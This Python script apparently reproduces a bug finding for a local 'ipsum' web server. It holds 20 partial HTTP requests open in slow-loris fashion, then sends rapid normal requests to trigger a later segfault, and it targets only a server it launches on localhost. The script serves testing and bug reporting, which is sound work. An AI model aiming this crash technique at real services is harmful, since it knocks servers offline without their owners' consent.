#!/usr/bin/env python3
"""Reproduce the slow-loris -> later segfault finding.

Hold a few incomplete HTTP requests (partial request line, never
finished), close them, then send normal requests. The server
answers for a while and then segfaults (rc=-11) during a later
normal request. A fresh server survives 300 identical rapid
requests, so the crash is triggered by the incomplete-request
sequence, not by request volume.

Usage: python3 repro-slowloris.py [port]
"""
import os
import socket
import subprocess
import sys
import time

SEED_DIR = "/home/hatch/workspace/ipsum/seed"
REG = "/home/hatch/workspace/ipsum/registry"
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18090
WORK = "/tmp/slowloris-work"
os.makedirs(WORK, exist_ok=True)
for f in ("dealers.json", "home.t", "search.t", "dealer.t"):
    open(os.path.join(WORK, f), "wb").write(open(os.path.join(REG, f), "rb").read())
serve = open(os.path.join(REG, "serve.ipsum")).read().replace("Listen 8080", "Listen %d" % PORT)
open(os.path.join(WORK, "serve.ipsum"), "w").write(serve)

p = subprocess.Popen([os.path.join(SEED_DIR, "ipsum"), "serve.ipsum"], cwd=WORK,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
time.sleep(1)


def send_raw(data):
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=2)
        s.settimeout(2)
        s.sendall(data)
        out = b""
        try:
            while True:
                c = s.recv(65536)
                if not c:
                    break
                out += c
        except socket.timeout:
            pass
        s.close()
        return out
    except OSError:
        return b""


GOOD = b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"
socks = []
for _ in range(20):
    try:
        s = socket.create_connection(("127.0.0.1", PORT), timeout=1)
        s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n")
        socks.append(s)
    except OSError:
        pass
print(f"holding {len(socks)} partial requests for 2s")
time.sleep(2)
print("good request during hold:", send_raw(GOOD)[:15] or b"(no response)")
for s in socks:
    try:
        s.close()
    except OSError:
        pass
time.sleep(1)
print("good request after close:", send_raw(GOOD)[:15], "alive:", p.poll() is None)
n = 0
died = None
for i in range(300):
    r = send_raw(GOOD)
    if r.startswith(b"HTTP/"):
        n += 1
    if p.poll() is not None:
        died = i + 1
        break
print(f"rapid-fire: answered {n}, died at request {died}, rc={p.poll()}")
if p.poll() is None:
    p.terminate()
    p.wait(timeout=3)
    print("server survived (crash is timing-dependent; try again)")
